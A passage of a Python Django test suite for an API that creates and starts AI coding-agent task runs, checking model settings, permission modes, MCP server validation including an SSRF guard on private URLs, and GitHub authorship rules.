        self.assertEqual(missing_artifact_ids, ["artifact-123"])
        mock_copy.assert_not_called()
        mock_tag.assert_called_once_with(
            staged_artifact["storage_path"],
            {
                "ttl_days": RUN_ARTIFACT_TTL_DAYS,
                "team_id": str(self.team.id),
            },
        )
        mock_workflow.assert_called_once()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_create_run_endpoint_creates_cloud_run_without_triggering_workflow(self, mock_workflow):
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/",
            {
                "environment": "cloud",
                "mode": "interactive",
                "branch": "release/direct-upload",
                "runtime_adapter": "codex",
                "model": "gpt-5.4",
                "reasoning_effort": "high",
                "initial_permission_mode": "auto",
                "run_source": "manual",
                "auto_publish": True,
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        task_run = TaskRun.objects.get(id=response.json()["id"])
        self.assertEqual(task_run.environment, TaskRun.Environment.CLOUD)
        self.assertEqual(task_run.status, TaskRun.Status.QUEUED)
        self.assertEqual(task_run.branch, "release/direct-upload")
        self.assertEqual(task_run.state["mode"], "interactive")
        self.assertEqual(task_run.state["pr_base_branch"], "release/direct-upload")
        self.assertEqual(task_run.state["runtime_adapter"], "codex")
        self.assertEqual(task_run.state["provider"], "openai")
        self.assertEqual(task_run.state["model"], "gpt-5.4")
        self.assertEqual(task_run.state["reasoning_effort"], "high")
        self.assertEqual(task_run.state["initial_permission_mode"], "auto")
        self.assertEqual(task_run.state["run_source"], "manual")
        self.assertEqual(task_run.state["auto_publish"], True)
        mock_workflow.assert_not_called()

    @parameterized.expand([("high",), ("off",)])
    def test_create_run_endpoint_accepts_pi_model_selection(self, thinking_level: str):
        task = self.create_task(runtime=Task.Runtime.PI)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/",
            {
                "environment": "cloud",
                "model": "gpt-5.6-terra",
                "reasoning_effort": thinking_level,
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        task_run = TaskRun.objects.get(id=response.json()["id"])
        self.assertEqual(task_run.state["model"], "gpt-5.6-terra")
        self.assertEqual(task_run.state["reasoning_effort"], thinking_level)

    @parameterized.expand(
        [
            ("runtime_adapter", {"runtime_adapter": "codex"}),
            ("context_window", {"context_window": "1m"}),
            ("fast_mode", {"fast_mode": True}),
            ("initial_permission_mode", {"initial_permission_mode": "plan"}),
            ("claude_model_access", {"claude_model_access": "own-subscription"}),
        ]
    )
    def test_create_run_endpoint_rejects_invalid_configuration_for_pi(
        self, field: str, pi_incompatible_config: dict[str, str | bool]
    ) -> None:
        task = self.create_task(runtime=Task.Runtime.PI)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/",
            {
                "environment": "cloud",
                "model": "gpt-5.6-terra",
                **pi_incompatible_config,
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(response.json()["attr"], field)

    @mock_anti_ssrf_dns_lookup()
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_create_run_endpoint_persists_imported_mcp_servers_outside_state(self, mock_workflow, _mock_dns_lookup):
        task = self.create_task()
        servers = [
            {
                "type": "http",
                "name": "grafana",
                "url": "https://mcp.grafana.example.com/mcp",
                "headers": [{"name": "Authorization", "value": "Bearer abc"}],
            },
            {"type": "sse", "name": "docs", "url": "https://docs.example.com/mcp", "headers": []},
        ]

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/",
            {
                "environment": "cloud",
                "mode": "interactive",
                "runtime_adapter": "claude",
                "model": "claude-sonnet-4-5",
                "imported_mcp_servers": servers,
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        task_run = TaskRun.objects.get(id=response.json()["id"])
        self.assertEqual(task_run.imported_mcp_servers, servers)
        # Header values are credentials: never echoed back, never in the plain state JSON.
        self.assertNotIn("imported_mcp_servers", response.json())
        self.assertNotIn("imported_mcp_servers", task_run.state)
        mock_workflow.assert_not_called()

    @mock_anti_ssrf_dns_lookup()
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_persists_imported_mcp_servers(self, mock_workflow, _mock_dns_lookup):
        task = self.create_task()
        servers = [{"type": "http", "name": "grafana", "url": "https://mcp.grafana.example.com/mcp", "headers": []}]

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"runtime_adapter": "claude", "model": "claude-sonnet-4-5", "imported_mcp_servers": servers},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        task_run = task.runs.latest("created_at")
        self.assertEqual(task_run.imported_mcp_servers, servers)
        self.assertNotIn("imported_mcp_servers", task_run.state)
        self.assertNotIn("imported_mcp_servers", json.dumps(response.json()))

    # FORCE_URL_VALIDATION exercises the real SSRF guard; otherwise is_url_allowed short-circuits in tests.
    @override_settings(FORCE_URL_VALIDATION=True)
    def test_create_run_endpoint_rejects_private_imported_mcp_server_urls(self):
        task = self.create_task()
        for url in ("http://192.168.1.4:8000/mcp", "http://10.0.0.5/mcp", "http://localhost:3001/mcp"):
            response = self.client.post(
                f"/api/projects/@current/tasks/{task.id}/runs/",
                {
                    "environment": "cloud",
                    "imported_mcp_servers": [{"type": "http", "name": "internal", "url": url, "headers": []}],
                },
                format="json",
            )
            self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST, url)
            self.assertIn("imported_mcp_servers", json.dumps(response.json()))
        self.assertEqual(task.runs.count(), 0)

    @parameterized.expand(
        [
            (
                "reserved_name",
                [{"type": "http", "name": "posthog", "url": "https://a.example.com", "headers": []}],
            ),
            (
                "duplicate_names",
                [
                    {"type": "http", "name": "dup", "url": "https://a.example.com", "headers": []},
                    {"type": "http", "name": "dup", "url": "https://b.example.com", "headers": []},
                ],
            ),
            (
                "duplicate_names_differing_case",
                [
                    {"type": "http", "name": "MyServer", "url": "https://a.example.com", "headers": []},
                    {"type": "http", "name": "myserver", "url": "https://b.example.com", "headers": []},
                ],
            ),
            (
                "too_many_servers",
                [
                    {"type": "http", "name": f"server-{i}", "url": "https://a.example.com", "headers": []}
                    for i in range(21)
                ],
            ),
            (
                "oversized_header_value",
                [
                    {
                        "type": "http",
                        "name": "big",
                        "url": "https://a.example.com",
                        "headers": [{"name": "Authorization", "value": "x" * 5000}],
                    }
                ],
            ),
        ]
    )
    def test_create_run_endpoint_rejects_invalid_imported_mcp_servers(self, _name, servers):
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/",
            {"environment": "cloud", "imported_mcp_servers": servers},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(task.runs.count(), 0)

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_create_run_endpoint_persists_relayed_mcp_servers_outside_state(self, mock_workflow):
        task = self.create_task()
        servers = [{"name": "playwright"}, {"name": "internal-cli"}]

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/",
            {
                "environment": "cloud",
                "mode": "interactive",
                "runtime_adapter": "claude",
                "model": "claude-sonnet-4-5",
                "relayed_mcp_servers": servers,
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        task_run = TaskRun.objects.get(id=response.json()["id"])
        self.assertEqual(task_run.relayed_mcp_servers, servers)
        # Names only, and still write-only: never echoed back, never in the plain state JSON.
        self.assertNotIn("relayed_mcp_servers", response.json())
        self.assertNotIn("relayed_mcp_servers", task_run.state)
        mock_workflow.assert_not_called()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_persists_relayed_mcp_servers(self, mock_workflow):
        task = self.create_task()
        servers = [{"name": "playwright"}]

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"runtime_adapter": "claude", "model": "claude-sonnet-4-5", "relayed_mcp_servers": servers},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        task_run = task.runs.latest("created_at")
        self.assertEqual(task_run.relayed_mcp_servers, servers)
        self.assertNotIn("relayed_mcp_servers", task_run.state)
        self.assertNotIn("relayed_mcp_servers", json.dumps(response.json()))

    @parameterized.expand(
        [
            ("reserved_name", [{"name": "posthog"}], None),
            ("duplicate_names", [{"name": "dup"}, {"name": "dup"}], None),
            ("duplicate_names_differing_case", [{"name": "MyServer"}, {"name": "myserver"}], None),
            ("too_many_servers", [{"name": f"server-{i}"} for i in range(21)], None),
            (
                "collides_with_imported_name_differing_case",
                [{"name": "Grafana"}],
                [{"type": "http", "name": "grafana", "url": "https://mcp.grafana.example.com/mcp", "headers": []}],
            ),
        ]
    )
    @mock_anti_ssrf_dns_lookup()
    def test_create_run_endpoint_rejects_invalid_relayed_mcp_servers(self, _name, relayed, imported, _mock_dns_lookup):
        task = self.create_task()
        body: dict = {"environment": "cloud", "relayed_mcp_servers": relayed}
        if imported is not None:
            body["imported_mcp_servers"] = imported

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/",
            body,
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(task.runs.count(), 0)

    @parameterized.expand(
        [
            ("reserved_name", [{"name": "posthog"}], None),
            ("duplicate_names_differing_case", [{"name": "MyServer"}, {"name": "myserver"}], None),
            (
                "collides_with_imported_name",
                [{"name": "grafana"}],
                [{"type": "http", "name": "grafana", "url": "https://mcp.grafana.example.com/mcp", "headers": []}],
            ),
        ]
    )
    @mock_anti_ssrf_dns_lookup()
    def test_run_endpoint_rejects_invalid_relayed_mcp_servers(self, _name, relayed, imported, _mock_dns_lookup):
        task = self.create_task()
        body: dict = {"relayed_mcp_servers": relayed}
        if imported is not None:
            body["imported_mcp_servers"] = imported

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            body,
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(task.runs.count(), 0)

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_create_run_endpoint_caches_user_github_token(self, mock_workflow):
        integration = Integration.objects.create(team=self.team, kind="github", config={"access_token": "token"})
        task = Task.objects.create(
            team=self.team,
            created_by=self.user,
            title="GitHub task",
            description="Ship it",
            origin_product=Task.OriginProduct.USER_CREATED,
            repository="posthog/posthog",
            github_integration=integration,
        )

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/",
            {
                "environment": "cloud",
                "pr_authorship_mode": "user",
                "github_user_token": "ghu_test_token",
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        task_run = TaskRun.objects.get(id=response.json()["id"])
        self.assertEqual(get_cached_github_user_token(str(task_run.id)), "ghu_test_token")
        mock_workflow.assert_not_called()

    @parameterized.expand(
        [
            ("user_created_requests_user", Task.OriginProduct.USER_CREATED, {"pr_authorship_mode": "user"}, None),
            ("posthog_ai_requests_user", Task.OriginProduct.POSTHOG_AI, {"pr_authorship_mode": "user"}, "bot"),
            ("posthog_ai_requests_nothing", Task.OriginProduct.POSTHOG_AI, {}, "bot"),
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_create_run_endpoint_user_authorship_without_github_identity_when_no_repo(
        self, _name, origin_product, authorship_request, expected_mode, mock_workflow
    ):
        task = self.create_task()
        task.origin_product = origin_product
        task.save(update_fields=["origin_product"])

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/",
            {
                "environment": "cloud",
                "run_source": "manual",
                **authorship_request,
            },
            format="json",
        )

        if expected_mode is None:
            self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
            self.assertEqual(response.json()["code"], "github_authorization_required")
        else:
            self.assertEqual(response.status_code, status.HTTP_201_CREATED)
            task_run = TaskRun.objects.get(id=response.json()["id"])
            self.assertEqual(task_run.state["pr_authorship_mode"], expected_mode)
        mock_workflow.assert_not_called()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_create_run_endpoint_persists_user_integration_when_no_repo(self, mock_workflow):
        task = self.create_task(created_by=self.user)
        user_integration = _grant_user_github_access(self.user)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/",
            {
                "environment": "cloud",
                "pr_authorship_mode": "user",
                "run_source": "manual",
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        task.refresh_from_db()
        self.assertEqual(task.github_user_integration_id, user_integration.id)
        mock_workflow.assert_not_called()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_create_run_endpoint_falls_back_to_team_integration_when_no_user_integration(self, mock_workflow):
        integration = Integration.objects.create(team=self.team, kind="github", config={"access_token": "token"})
        task = self.create_task(created_by=self.user)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/",
            {
                "environment": "cloud",
                "pr_authorship_mode": "user",
                "run_source": "manual",
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        task.refresh_from_db()
        task_run = TaskRun.objects.get(id=response.json()["id"])
        self.assertEqual(task.github_integration_id, integration.id)
        self.assertIsNone(task.github_user_integration_id)
        self.assertEqual(task_run.state["pr_authorship_mode"], "bot")
        mock_workflow.assert_not_called()

    @parameterized.expand(
        [
            (endpoint, available, is_creator)
            for endpoint in ("runs", "run")
            for available in ("user_integration", "team_integration_only", "existing_team_integration")
            for is_creator in (True, False)
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoints_reject_user_authorship_for_refused_repo_less_task(
        self, endpoint, available, is_creator, mock_workflow
    ):
        integration = Integration.objects.create(team=self.team, kind="github", config={"access_token": "token"})
        creator = self.user if is_creator else self.create_organization_user("task-creator")
        if available == "user_integration":
            _grant_user_github_access(creator)
        task = self.create_task(created_by=creator)
        task.origin_product = Task.OriginProduct.WORKFLOW
        task.github_integration = integration if available == "existing_team_integration" else None
        task.save(update_fields=["origin_product", "github_integration"])

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/{endpoint}/",
            {
                "environment": "cloud",
                "pr_authorship_mode": "user",
                "run_source": "manual",
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST, response.json())
        self.assertEqual(response.json()["code"], "github_authorization_required")
        self.assertFalse(task.runs.exists())
        task.refresh_from_db()
        self.assertEqual(
            task.github_integration_id, integration.id if available == "existing_team_integration" else None
        )
        self.assertIsNone(task.github_user_integration_id)
        mock_workflow.assert_not_called()

    @parameterized.expand(
        [
            ("create_run_user_authored", "runs", "user", None, {"github_access": "none"}, "bot", False),
            ("create_run_bot_authored", "runs", "bot", None, {"github_access": "none"}, "bot", False),
            ("run_user_authored", "run", "user", None, {"github_access": "none"}, "bot", False),
            ("run_bot_authored", "run", "bot", None, {"github_access": "none"}, "bot", False),
            ("run_caller_token", "run", "user", "ghu_test_token", {"github_access": "none"}, "bot", False),
            ("create_run_without_a_limit", "runs", "user", None, None, "user", True),
            ("create_run_with_a_read_limit", "runs", "user", None, {"github_access": "read"}, "user", True),
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_starting_a_run_honors_the_task_github_access_limit(
        self,
        _name: str,
        endpoint: str,
        requested_mode: str,
        github_user_token: str | None,
        options: dict | None,
        expected_mode: str,
        attached: bool,
        _mock_workflow,
    ):
        Integration.objects.create(team=self.team, kind="github", config={"access_token": "token"})
        user_integration = _grant_user_github_access(self.user)
        task = self.create_task(created_by=self.user)
        task.repository = "posthog/posthog"
        task.options = options
        task.save(update_fields=["repository", "options"])
        payload = {"pr_authorship_mode": requested_mode, "run_source": "manual"}
        if endpoint == "runs":
            payload["environment"] = "cloud"
        else:
            payload.update(mode="interactive", branch="main")
        if github_user_token:
            payload["github_user_token"] = github_user_token

        response = self.client.post(f"/api/projects/@current/tasks/{task.id}/{endpoint}/", payload, format="json")

        self.assertIn(response.status_code, (status.HTTP_200_OK, status.HTTP_201_CREATED), response.content)
        task.refresh_from_db()
        run_id = response.json()["id"] if endpoint == "runs" else response.json()["latest_run"]["id"]
        task_run = TaskRun.objects.get(id=run_id)
        self.assertEqual(task_run.state["pr_authorship_mode"], expected_mode)
        self.assertEqual(task.github_user_integration_id, user_integration.id if attached else None)
        self.assertIsNone(task.github_integration_id)
        self.assertEqual("github_credential_source" in task_run.state, attached)
        self.assertIsNone(get_cached_github_user_token(run_id))

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_create_run_endpoint_cannot_start_a_product_private_account_audit(self, mock_workflow):
        Integration.objects.create(team=self.team, kind="github", config={"access_token": "token"})
        _grant_user_github_access(self.user)
        task = self.create_task(created_by=self.user)
        task.origin_product = Task.OriginProduct.ACCOUNT_AUDIT
        task.internal = True
        task.save(update_fields=["origin_product", "internal"])

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/",
            {
                "environment": "cloud",
                "pr_authorship_mode": "user",
                "run_source": "manual",
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)
        mock_workflow.assert_not_called()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    @patch(
        "products.tasks.backend.facade.api.get_task_run_detail", side_effect=AssertionError("Run details not needed")
    )
    def test_start_run_endpoint_triggers_workflow_for_existing_cloud_run(self, _mock_detail, mock_workflow):
        task = self.create_task()
        task_run = task.create_run(environment=TaskRun.Environment.CLOUD)
        task_run.artifacts = [
            build_task_artifact_entry(
                artifact_id="artifact-123",
                name="spec.pdf",
                artifact_type="user_attachment",
                source="user_attachment",
                size=4096,
                content_type="application/pdf",
                storage_path=f"tasks/artifacts/team_{self.team.id}/task_{task.id}/run_{task_run.id}/artifact-123_spec.pdf",
            )
        ]
        task_run.save(update_fields=["artifacts", "updated_at"])

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{task_run.id}/start/",
            {
                "pending_user_message": "Read the file first",
                "pending_user_artifact_ids": ["artifact-123"],
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        task_run.refresh_from_db()
        self.assertEqual(task_run.state["pending_user_message"], "Read the file first")
        self.assertEqual(task_run.state["pending_user_artifact_ids"], ["artifact-123"])
        mock_workflow.assert_called_once_with(
            task_id=str(task.id),
            run_id=str(task_run.id),
            team_id=task.team.id,
            user_id=self.user.id,
            posthog_mcp_scopes="full",
        )

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_start_run_endpoint_starts_pi_task(self, mock_workflow):
        task = self.create_task(runtime=Task.Runtime.PI)
        task_run = task.create_run(environment=TaskRun.Environment.CLOUD)

        response = self.client.post(f"/api/projects/@current/tasks/{task.id}/runs/{task_run.id}/start/")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        mock_workflow.assert_called_once()
        workflow_input = mock_workflow.call_args.kwargs
        self.assertEqual(workflow_input["task_id"], str(task.id))
        self.assertEqual(workflow_input["run_id"], str(task_run.id))
        self.assertEqual(workflow_input["initial_message"].message, "Test Description")
        self.assertEqual(workflow_input["initial_message"].artifact_ids, [])
        self.assertNotIn("pending_user_message", task_run.state)

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_start_run_endpoint_returns_not_found_before_pi_runtime_gate(self, mock_workflow):
        task = self.create_task(runtime=Task.Runtime.PI)
        self.set_tasks_feature_flag(False)

        response = self.client.post(f"/api/projects/@current/tasks/{task.id}/runs/{uuid.uuid4()}/start/")

        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)
        mock_workflow.assert_not_called()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_start_run_endpoint_rejects_missing_run_artifacts(self, mock_workflow):
        task = self.create_task()
        task_run = task.create_run(environment=TaskRun.Environment.CLOUD)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{task_run.id}/start/",
            {"pending_user_artifact_ids": ["artifact-123"]},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(
            response.json(),
            {
                "detail": "Some pending_user_artifact_ids are invalid for this run",
                "missing_artifact_ids": ["artifact-123"],
            },
        )
        mock_workflow.assert_not_called()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_start_run_endpoint_rejects_non_startable_status(self, mock_workflow):
        task = self.create_task()
        task_run = task.create_run(environment=TaskRun.Environment.CLOUD)
        task_run.status = TaskRun.Status.COMPLETED
        task_run.save(update_fields=["status", "updated_at"])

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{task_run.id}/start/",
            {"pending_user_message": "Retry this"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(
            response.json(),
            {"error": "Only queued or not_started cloud runs can be started (current status: completed)"},
        )
        mock_workflow.assert_not_called()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_start_run_endpoint_rejects_scheduled_run(self, mock_workflow):
        task = self.create_task()
        task_run = task.create_run(
            environment=TaskRun.Environment.CLOUD,
            scheduled_at=django_timezone.now() + timedelta(days=1),
        )

        response = self.client.post(f"/api/projects/@current/tasks/{task.id}/runs/{task_run.id}/start/")

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(
            response.json(),
            {"error": "This run is scheduled to start automatically. Wait for it to start, or create a new run."},
        )
        mock_workflow.assert_not_called()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_start_run_endpoint_rolls_back_pending_state_when_workflow_trigger_fails(self, mock_workflow):
        mock_workflow.side_effect = RuntimeError("workflow start failed")
        task = self.create_task()
        task_run = task.create_run(environment=TaskRun.Environment.CLOUD)
        task_run.state = {"existing_key": "keep-me"}
        task_run.artifacts = [
            build_task_artifact_entry(
                artifact_id="artifact-123",
                name="spec.pdf",
                artifact_type="user_attachment",
                source="user_attachment",
                size=4096,
                content_type="application/pdf",
                storage_path=f"tasks/artifacts/team_{self.team.id}/task_{task.id}/run_{task_run.id}/artifact-123_spec.pdf",
            )
        ]
        task_run.save(update_fields=["state", "artifacts", "updated_at"])

        self.client.raise_request_exception = False
        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{task_run.id}/start/",
            {
                "pending_user_message": "Read the file first",
                "pending_user_artifact_ids": ["artifact-123"],
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_500_INTERNAL_SERVER_ERROR)
        task_run.refresh_from_db()
        self.assertEqual(task_run.state, {"existing_key": "keep-me"})
        mock_workflow.assert_called_once_with(
            task_id=str(task.id),
            run_id=str(task_run.id),
            team_id=task.team.id,
            user_id=self.user.id,
            posthog_mcp_scopes="full",
        )

    @parameterized.expand(
        [
            ("default",),
            ("acceptEdits",),
            ("plan",),
            ("bypassPermissions",),
            ("auto",),
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_persists_initial_permission_mode(self, mode, mock_workflow):
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"initial_permission_mode": mode, "runtime_adapter": "claude", "model": "claude-sonnet-4-6"},
            format="json",
        )

        assert response.status_code == status.HTTP_200_OK
        task_run = TaskRun.objects.get(id=response.json()["latest_run"]["id"])
        assert task_run.state["initial_permission_mode"] == mode
        mock_workflow.assert_called_once()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_omits_initial_permission_mode_when_not_set(self, mock_workflow):
        task = self.create_task()

        response = self.client.post(f"/api/projects/@current/tasks/{task.id}/run/")

        assert response.status_code == status.HTTP_200_OK
        task_run = TaskRun.objects.get(id=response.json()["latest_run"]["id"])
        assert "initial_permission_mode" not in (task_run.state or {})
        mock_workflow.assert_called_once()

    @parameterized.expand(
        [
            ("rtk_enabled", True),
            ("rtk_enabled", False),
            ("benjamin_enabled", True),
            ("benjamin_enabled", False),
            ("claude_model_access", "own-subscription"),
            ("claude_model_access", "posthog-gateway"),
            ("codex_model_access", "own-subscription"),
            ("codex_model_access", "posthog-gateway"),
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_persists_agent_toggle(self, field, value, mock_workflow):
        task = self.create_task()
        payload = {field: value}
        if field == "codex_model_access":
            payload.update(runtime_adapter="codex", model="gpt-5.4")

        response = self._oauth_client(ARRAY_APP_CLIENT_ID_DEV).post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            payload,
            format="json",
        )

        assert response.status_code == status.HTTP_200_OK
        task_run = TaskRun.objects.get(id=response.json()["latest_run"]["id"])
        assert task_run.state[field] == value
        mock_workflow.assert_called_once()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_accepts_claude_plan_from_api_key(self, mock_workflow):
        """Unattended automation has no Desktop to start from, but it can still relay the
        token its own key's owner saved — so the key is allowed to make the choice."""
        task = self.create_task()
        api_key_value = generate_random_token_personal()
        PersonalAPIKey.objects.create(
            user=self.user,
            label="Task script",
            secure_value=hash_key_value(api_key_value),
            scopes=["task:write"],
        )
        client = APIClient()
        client.credentials(HTTP_AUTHORIZATION=f"Bearer {api_key_value}")

        response = client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"claude_model_access": "own-subscription"},
            format="json",
        )

        assert response.status_code == status.HTTP_200_OK
        task_run = TaskRun.objects.get(id=response.json()["latest_run"]["id"])
        assert task_run.state["claude_model_access"] == "own-subscription"
        mock_workflow.assert_called_once()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_still_rejects_claude_plan_from_a_session(self, mock_workflow):
        """The relaxation is for Desktop and API keys only. A browser session has nothing
        that can answer the run's credential request.

        A fresh client with `force_login`, not `self.client`: the shared one is wired up
        with `force_authenticate`, which leaves no `successful_authenticator` at all, so it
        would pass this test without ever exercising SessionAuthentication."""
        task = self.create_task()
        client = APIClient()
        client.force_login(self.user)

        response = client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"claude_model_access": "own-subscription"},
            format="json",
        )

        assert response.status_code == status.HTTP_400_BAD_REQUEST
        assert response.json()["attr"] == "claude_model_access"
        assert not task.runs.exists()
        mock_workflow.assert_not_called()

    @parameterized.expand([("rtk_enabled",), ("benjamin_enabled",), ("claude_model_access",)])
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_omits_agent_toggle_when_not_set(self, field, mock_workflow):
        task = self.create_task()

        response = self.client.post(f"/api/projects/@current/tasks/{task.id}/run/")

        assert response.status_code == status.HTTP_200_OK
        task_run = TaskRun.objects.get(id=response.json()["latest_run"]["id"])
        assert field not in (task_run.state or {})
        mock_workflow.assert_called_once()

    @parameterized.expand(
        [
            ("claude", "claude-opus-5", "claude_model_access", "claude_subscription_user_id"),
            ("codex", "gpt-5.4", "codex_model_access", "codex_subscription_user_id"),
        ]
    )
    def test_create_run_endpoint_persists_subscription_choice(self, adapter, model, access_field, owner_field):
        task = self.create_task()

        response = self._oauth_client(ARRAY_APP_CLIENT_ID_DEV).post(
            f"/api/projects/@current/tasks/{task.id}/runs/",
            {"environment": "cloud", "runtime_adapter": adapter, "model": model, access_field: "own-subscription"},
            format="json",
        )

        assert response.status_code == status.HTTP_201_CREATED, response.json()
        task_run = TaskRun.objects.get(id=response.json()["id"])
        assert task_run.state[access_field] == "own-subscription"
        assert task_run.state[owner_field] == self.user.id

    @parameterized.expand(
        [
            (endpoint, claude_access, codex_access)
            for endpoint in ("run", "runs")
            for claude_access, codex_access in (
                ("own-subscription", "own-subscription"),
                ("posthog-gateway", "own-subscription"),
            )
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_rejects_invalid_subscription_choice(
        self, endpoint: str, claude_access: str, codex_access: str, mock_workflow: MagicMock
    ) -> None:
        task = self.create_task()
        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/{endpoint}/",
            {
                "runtime_adapter": "claude",
                "model": "claude-opus-5",
                "claude_model_access": claude_access,
                "codex_model_access": codex_access,
            },
            format="json",
        )
        assert response.status_code == status.HTTP_400_BAD_REQUEST, response.json()
        assert not TaskRun.objects.filter(task=task).exists()
        mock_workflow.assert_not_called()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_rejects_invalid_initial_permission_mode(self, mock_workflow):
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"initial_permission_mode": "invalid_mode"},
            format="json",
        )

        assert response.status_code == status.HTTP_400_BAD_REQUEST
        mock_workflow.assert_not_called()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_combines_pending_user_message_and_initial_permission_mode(self, mock_workflow):
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {
                "pending_user_message": "Start with this",
                "initial_permission_mode": "plan",
                "runtime_adapter": "claude",
                "model": "claude-sonnet-4-6",
            },
            format="json",
        )

        assert response.status_code == status.HTTP_200_OK
        task_run = TaskRun.objects.get(id=response.json()["latest_run"]["id"])
        assert task_run.state["pending_user_message"] == "Start with this"
        assert task_run.state["initial_permission_mode"] == "plan"
        mock_workflow.assert_called_once()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_persists_pr_authorship_metadata(self, mock_workflow):
        task = self.create_task()
        task.repository = "posthog/posthog"
        task.created_by = self.user
        task.save(update_fields=["repository", "created_by"])
        user_integration = _grant_user_github_access(self.user)

        response = self.client.post(
